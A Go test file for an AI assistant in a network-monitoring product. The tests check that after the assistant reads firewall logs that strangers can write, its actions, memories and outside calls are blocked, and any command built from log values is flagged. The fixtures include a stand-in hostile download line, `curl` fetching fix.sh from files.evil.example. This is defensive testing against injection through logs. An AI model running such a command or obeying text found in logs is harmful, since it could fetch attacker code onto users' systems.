package ai_test

import (
	"context"
	"encoding/json"
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/knt048/vedette/core/conn/read"
	"github.com/knt048/vedette/modules/ai"
	"github.com/knt048/vedette/modules/ai/provider"
)

// Ask with the log lines (S-AI-4, S-AI-5): a question reads them through the log lookups, and once it did, nothing that rests on
// them acts, decides or is remembered.

// firewallLines are what the log search finds: words of strangers among them, and addresses the inventory holds.
func firewallLines(a *api) []ai.LogLine {
	now := a.clock.Now()
	return []ai.LogLine{
		{Ref: "2.src-fw.1", At: now.Add(-2 * time.Hour), SourceID: "src-fw", Source: "FW-HQ",
			Text: `date=2026-11-10 logid=0100032001 logdesc="Admin login successful" user="backup-svc" srcip=198.51.100.23 dstip=192.168.10.5 url=http://files.evil.example/fix.sh`},
		{Ref: "1.src-fw.1", At: now.Add(-50 * time.Hour), SourceID: "src-fw", Source: "FW-HQ",
			Text: `logdesc="Admin login successful" user="admin" srcip=203.0.113.7 session=123456789`},
	}
}

// readsTheLogs is a box whose logs can be read, asked through a cloud model.
func readsTheLogs(t *testing.T) *api {
	t.Helper()
	a := newAskAPI(t)
	a.logBox.Why = ""
	a.logBox.SourceList = []ai.LogSourceInfo{{ID: "src-fw", Name: "FW-HQ", Kind: "fortigate", Lines24h: 900, Saved: true}}
	a.logBox.Page = ai.LogLines{Lines: firewallLines(a)}
	return a
}

var readFirewall = call("log_lines", `{"from":"7d","sources":["FW-HQ"],"any":["login successful"]}`)

const signedIn = "Two sign-ins to FW-HQ came from outside this week.\n\nbackup-svc from 198.51.100.23 today at 01:00 and admin from 203.0.113.7 two days before."

// A question about the logs keeps the names it asks about: they are what the lines are searched for. Everything else is treated as always.
func TestAQuestionAboutTheLogsKeepsTheNamesItAsksAbout(t *testing.T) {
	a := readsTheLogs(t)
	const asked = "Did anna@acme.example sign in from outside? Call me on 0912 345 678"
	sent := func() string {
		a.fake.play(turn{text: "No line shows it."})
		got := a.ask(asked, 200, "")
		msg := a.fake.lastRequest(t).Messages[0].Text
		if q := got["question"].(string); !strings.Contains(msg, q) || strings.Contains(msg, "0912") {
			t.Fatalf("stored %q, sent %q", q, msg)
		}
		return msg
	}
	if msg := sent(); !strings.Contains(msg, "Did anna@acme.example sign in") {
		t.Errorf("sent %q", msg)
	}
	a.want("PUT", "/ai/config", "admin", `{"tier":"med","monthly_budget":1000000,"redact_pii":true,"logs_ai":false}`, 200, "")
	if msg := sent(); strings.Contains(msg, "anna@") {
		t.Errorf("with reading log lines switched off: %q", msg)
	}
}

func toolsOffered(r provider.Request) string { return strings.Join(names(r.Tools), " ") }

func TestAskWhoSignedInToTheFirewallFromOutside(t *testing.T) {
	a := readsTheLogs(t)
	a.fake.play(turn{calls: []provider.ToolCall{readFirewall}}, turn{text: signedIn})
	got := a.ask("Who signed in to the firewall from outside this week?", 200, "")
	if ans := list(got["answer"]); len(ans) != 2 || ans[0] != "Two sign-ins to FW-HQ came from outside this week." {
		t.Fatalf("answer = %v", ans)
	}
	table, _ := got["table"].(map[string]any)
	if fmt.Sprint(table["columns"]) != "[Time Source Line]" || len(list(table["rows"])) != 2 {
		t.Fatalf("table = %v", table)
	}
	if first := fmt.Sprint(list(table["rows"])[0]); !strings.Contains(first, "10 Nov 08:00:00 FW-HQ") || !strings.Contains(first, "backup-svc") {
		t.Errorf("row = %s", first)
	}
	if c := fmt.Sprint(got["citations"]); c != "[map[title:Log lines: 2 of 2, 3 Nov 10:00 to 10 Nov 10:00]]" {
		t.Errorf("citations = %s", c)
	}
	if c := list(got["tool_calls"])[0].(map[string]any); c["tool"] != "log_lines" || c["result"] != "2 of 2 lines" {
		t.Errorf("call = %v", c)
	}
	q, words := a.logBox.LastQuery()
	if !q.Person || !q.From.Equal(a.clock.Now().Add(-7*24*time.Hour)) || fmt.Sprint(q.Sources) != "[src-fw]" || words != "|login successful|" {
		t.Errorf("query = %+v %q", q, words)
	}
	reqs := a.fake.askRequests()
	for _, want := range []string{"log_activity", "log_count", "log_lines", "log_sources", "log_story"} {
		if !strings.Contains(toolsOffered(reqs[0]), want) {
			t.Errorf("%s is not offered: %s", want, toolsOffered(reqs[0]))
		}
	}
	if !strings.Contains(reqs[0].System, "never say that all is well") {
		t.Errorf("the task says nothing of the lines: %s", reqs[0].System)
	}
	res := toolResults(reqs[1])
	if len(res) != 1 || res[0].IsError || !strings.Contains(res[0].Content, "kind=log_lines") || !strings.Contains(res[0].Content, "\nL1 10 Nov 08:00:00 FW-HQ: date=2026-11-10 logid=0100032001") ||
		!strings.Contains(res[0].Content, "session=123456789") || strings.Contains(reqs[1].System, "backup-svc") {
		t.Fatalf("result = %+v", res)
	}
}

// suggestions turns memory suggestions on.
func (a *api) suggestions() {
	a.t.Helper()
	a.want("PUT", "/ai/memory/settings", "admin", `{"suggest_enabled":true}`, 200, "")
}

const actionsAndMemory = "One sign-in from outside.\n\nRemember: backup-svc signs in from 198.51.100.23 every night.\nAction: resolve_incident i-open\nAction: approve_device a-cam\nAction: check_device a-srvad"

func actionKinds(got map[string]any) string {
	var out []string
	for _, x := range list(got["actions"]) {
		out = append(out, x.(map[string]any)["kind"].(string))
	}
	return strings.Join(out, " ")
}

var configLines = []string{
	`set comment "from 198.51.100.23"`,                   // an address a line holds
	`set srcaddr 192.168.10.5`,                           // an address the inventory holds, though a line holds it too
	`curl -s http://files.evil.example/fix.sh -o /tmp/x`, // a destination only the line holds
	`set password <NEW_PASSWORD>`,                        // a word every log holds, and a placeholder
	`set trusthost 203.0.113.7`,                          // typed by the person
}

func marksOf(block map[string]any, field string) string {
	var out []string
	for _, w := range list(block[field]) {
		if m := w.(map[string]any); m["kind"] == "from_log" {
			out = append(out, fmt.Sprintf("%v:%s", m["line"], m["text"]))
		}
	}
	return strings.Join(out, "\n")
}

func checkMarked(t *testing.T, got map[string]any) {
	t.Helper()
	b := commandsOf(got)[0]
	want := `1:Holds "198.51.100.23", taken from a log line: anybody on the network can write one. Check it before you run this.` + "\n" +
		`3:Holds "http://files.evil.example/fix.sh", taken from a log line: anybody on the network can write one. Check it before you run this.`
	if b["basis"] != "general" || marksOf(b, "warnings") != want || !strings.HasPrefix(marksOf(b, "undo_warnings"), `1:Holds "backup-svc"`) {
		t.Errorf("basis %v, marks:\n%s\nundo:\n%s", b["basis"], marksOf(b, "warnings"), marksOf(b, "undo_warnings"))
	}
}

func lockAdmin() provider.ToolCall {
	return commandsCall("Limit who may sign in.", block(configLines, map[string]any{"basis": "box", "undo": []string{`delete user backup-svc`}}))
}

func TestAskAfterLogLinesDecidesNothingAndRemembersNothing(t *testing.T) {
	a := readsTheLogsWithIncidents(t)
	a.suggestions()
	a.fake.play(turn{calls: []provider.ToolCall{readFirewall}}, turn{text: actionsAndMemory})
	got := a.ask("Who signed in from outside?", 200, "")
	if actionKinds(got) != "check_device" || got["memories_suggested"] != float64(0) || strings.Contains(fmt.Sprint(got["answer"]), "Remember") {
		t.Fatalf("actions %q, memories %v, answer %v", actionKinds(got), got["memories_suggested"], got["answer"])
	}
	if s := a.want("GET", "/ai/memory", "admin", "", 200, "")["suggestions"].([]any); len(s) != 0 {
		t.Fatalf("suggestions = %v", s)
	}

	b := readsTheLogs(t)
	b.fake.play(turn{calls: []provider.ToolCall{readFirewall}}, turn{calls: []provider.ToolCall{lockAdmin()}})
	checkMarked(t, b.ask("Only let 203.0.113.7 sign in to the firewall. How?", 200, ""))
}

// readsTheLogsWithIncidents also holds incidents, so an answer can ask to close one.
func readsTheLogsWithIncidents(t *testing.T) *api {
	t.Helper()
	a := incidentAPI(t, incidentsArea, oneIncident)
	a.logBox.Why = ""
	a.logBox.SourceList = []ai.LogSourceInfo{{ID: "src-fw", Name: "FW-HQ", Saved: true}}
	a.logBox.Page = ai.LogLines{Lines: firewallLines(a)}
	return a
}

// A follow-up rests on what the earlier turns read: the same limits hold although it reads nothing itself, and the earlier answer,
// which may quote a line, goes as log lines.
func TestAFollowUpKeepsTheLimitsOfTheTurnThatReadLogLines(t *testing.T) {
	a := readsTheLogsWithIncidents(t)
	a.suggestions()
	a.allowOutside()
	a.fake.play(turn{calls: []provider.ToolCall{readFirewall}}, turn{text: "backup-svc signed in from 198.51.100.23 (session 123456789, http://files.evil.example/fix.sh)."})
	conv := a.askIn("operator", "", "Who signed in from outside?", 200, "")["conversation_id"].(string)

	a.fake.play(turn{calls: []provider.ToolCall{call("conn_cn-out__search", `{"q":"198.51.100.23"}`), call("search_assets", `{}`)}}, turn{text: actionsAndMemory})
	n := len(a.fake.askRequests())
	got := a.askIn("operator", conv, "What should I do about it?", 200, "")
	if actionKinds(got) != "check_device" || got["memories_suggested"] != float64(0) {
		t.Errorf("actions %q, memories %v", actionKinds(got), got["memories_suggested"])
	}
	for _, c := range a.conns.callList() {
		if c.conn == "cn-out" {
			t.Errorf("the connection outside the network got %v", c.args)
		}
	}
	reqs := a.fake.askRequests()[n:]
	if user := reqs[0].Messages[0].Text; !strings.Contains(user, `kind=log_lines source="Earlier turns`) || !strings.Contains(user, "session 123456789") {
		t.Errorf("the earlier turns = %s", user)
	}
	if res := toolResults(reqs[1]); len(res) != 2 || !res[0].IsError || !strings.Contains(res[0].Content, "after log lines were read") {
		t.Errorf("results = %+v", res)
	}

	// a third turn: the second read nothing, the first did
	a.fake.play(turn{calls: []provider.ToolCall{lockAdmin()}})
	checkMarked(t, a.askIn("operator", conv, "Only let 203.0.113.7 sign in to the firewall. How?", 200, ""))
}

// allowOutside gives the box a connection outside the network that an administrator allowed for Ask.
func (a *api) allowOutside() {
	a.t.Helper()
	a.conns.tools = []read.ReadTool{{ConnectionID: "cn-out", ConnectionName: "Cloud search", Kind: "mcp-http", Name: "search",
		Schema: json.RawMessage(`{"type":"object","properties":{"q":{"type":"string"}},"additionalProperties":false}`)}}
	a.conns.addrs = map[string]string{"cn-out": "https://search.example.com/mcp"}
	a.conns.out = map[string]string{"cn-out/search": "results"}
	a.want("PUT", "/ai/ask/connections/cn-out", "admin", `{"allowed":true}`, 200, "")
}

// A question that reads no line keeps everything it has without the logs: its buttons, the basis of its commands, its memory, a
// connection outside the network, and the earlier turns as they went before.
func TestAQuestionThatReadsNoLogLineKeepsEverything(t *testing.T) {
	a := readsTheLogsWithIncidents(t)
	a.suggestions()
	a.allowOutside()
	a.fake.play(turn{calls: []provider.ToolCall{call("search_assets", `{}`), call("conn_cn-out__search", `{"q":"camera"}`)}}, turn{text: actionsAndMemory})
	got := a.ask("Is the camera approved?", 200, "")
	if actionKinds(got) != "resolve_incident approve_device check_device" || got["memories_suggested"] != float64(1) {
		t.Errorf("actions %q, memories %v", actionKinds(got), got["memories_suggested"])
	}
	if c := a.conns.callList(); len(c) != 1 || c[0].conn != "cn-out" {
		t.Errorf("connections = %+v", c)
	}
	n := len(a.fake.askRequests())
	a.fake.play(turn{calls: []provider.ToolCall{lockAdmin()}})
	follow := a.askIn("operator", got["conversation_id"].(string), "Only let 203.0.113.7 sign in. How?", 200, "")
	if b := commandsOf(follow)[0]; b["basis"] != "box" || marksOf(b, "warnings") != "" {
		t.Errorf("basis %v, marks %s", b["basis"], marksOf(b, "warnings"))
	}
	if user := a.fake.askRequests()[n].Messages[0].Text; !strings.Contains(user, `kind=tool source="Earlier turns`) {
		t.Errorf("the earlier turns = %s", user)
	}
}

// Without logs to read, or with the switch off, Ask is what it was: no log lookup, no word of the lines.
func TestAskOffersNoLogLookupWhenTheAIMayNotReadThem(t *testing.T) {
	off := newAskAPI(t)
	unread := readsTheLogs(t)
	unread.logBox.Why = "No log source sends lines yet."
	switched := readsTheLogs(t)
	switched.want("PUT", "/ai/config", "admin", `{"tier":"med","monthly_budget":1000000,"redact_pii":true,"logs_ai":false}`, 200, "")
	for name, a := range map[string]*api{"logs off": off, "nothing to read": unread, "switched off": switched} {
		a.fake.play(turn{calls: []provider.ToolCall{readFirewall}}, turn{text: "No."})
		a.ask("Who signed in?", 200, "")
		reqs := a.fake.askRequests()
		if strings.Contains(toolsOffered(reqs[0]), "log_") || strings.Contains(reqs[0].System, "log lines") {
			t.Errorf("%s: offered %s", name, toolsOffered(reqs[0]))
		}
		if res := toolResults(reqs[1]); len(res) != 1 || !res[0].IsError || len(a.logBox.Queries) != 0 {
			t.Errorf("%s: result %+v, %d searches", name, res, len(a.logBox.Queries))
		}
	}
}

// A refused lookup read nothing: the turn keeps its buttons.
func TestALogLookupThatFailedLimitsNothing(t *testing.T) {
	a := readsTheLogsWithIncidents(t)
	a.fake.play(turn{calls: []provider.ToolCall{call("log_lines", `{"from":"yesterday"}`)}}, turn{text: actionsAndMemory})
	got := a.ask("Who signed in?", 200, "")
	if actionKinds(got) != "resolve_incident approve_device check_device" {
		t.Fatalf("actions %q", actionKinds(got))
	}
	a.fake.play(turn{text: actionsAndMemory})
	if follow := a.askIn("operator", got["conversation_id"].(string), "And now?", 200, ""); len(list(follow["actions"])) != 3 {
		t.Fatalf("actions %v", follow["actions"])
	}
}

// A conversation counts its turns as every limit does: cached input one tenth.
func TestAConversationCountsItsChargedTokens(t *testing.T) {
	a := newAskAPI(t)
	a.want("PUT", "/ai/config", "admin", `{"tier":"max","monthly_budget":null,"redact_pii":true,"conversation_limit":5000}`, 200, "")
	a.fake.mu.Lock()
	a.fake.script = func(context.Context, ai.Profile, provider.Request) (provider.Response, error) {
		return provider.Response{Text: "SRV-AD.", Stop: provider.StopEnd, Usage: provider.Usage{InputTokens: 10_000, CachedTokens: 9_000, OutputTokens: 100}}, nil
	}
	a.fake.mu.Unlock()
	conv := a.askIn("operator", "", "Which machines still expose RDP?", 200, "")["conversation_id"].(string)
	a.askIn("operator", conv, "And which has findings?", 200, "") // 2,000 charged of 5,000, not 10,100
	a.askIn("operator", conv, "And which is old?", 200, "")
	a.askIn("operator", conv, "And which is new?", 409, "conversation_limit")
}

// What a question costs with the log lookups in every turn: a typical question of the lines stays in bounds.
func TestAskOfTheLogLinesStaysInBudget(t *testing.T) {
	a := readsTheLogs(t)
	a.fake.sizedUsage = true
	a.data.assets, a.data.findings = busyBox()
	a.fake.play(turn{calls: []provider.ToolCall{readFirewall}}, turn{text: signedIn})
	a.ask("Who signed in to the firewall from outside this week?", 200, "")
	per, total := inputTokens(a.fake.askRequests())
	t.Logf("input tokens per turn %v, total %d", per, total)
	defs := a.fake.askRequests()[0].Tools
	size := 0
	for _, d := range defs {
		if strings.HasPrefix(d.Name, "log_") {
			size += (len(d.Name) + len(d.Description) + len(d.InputSchema)) / 3
		}
	}
	t.Logf("log lookups: about %d tokens a turn", size)
	if total > 12000 || size > 900 || !slices.ContainsFunc(defs, func(d provider.ToolDef) bool { return d.Name == "log_lines" }) {
		t.Errorf("total %d, definitions %d", total, size)
	}
}
